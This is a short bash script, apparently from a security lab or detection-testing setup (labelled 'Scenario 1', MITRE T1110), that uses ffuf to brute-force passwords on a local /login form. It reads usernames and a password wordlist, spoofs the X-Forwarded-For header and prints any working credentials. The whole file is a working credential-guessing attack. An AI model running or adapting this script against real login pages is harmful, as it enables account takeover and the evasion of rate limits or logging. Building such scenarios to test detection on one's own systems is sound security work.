#!/usr/bin/env bash
# Scenario 1 : brute force sur /login (ffuf) -- MITRE T1110
while read -r i
do
     pass=$(ffuf -u http://127.0.0.1:3000/login \
          -X POST \
          -d "email=$i@supportdesk.local&password=FUZZ" \
          -H "Content-Type: application/x-www-form-urlencoded" \
          -H "X-Forwarded-For: 203.0.113.42" \
          -w attacks/scripts/wordlists/mots.txt \
          -mr "dashboard" \
          -s)

     if [ -n "$pass" ]; then
          echo "$i : $pass"
     fi
done < attacks/scripts/wordlists/users.txt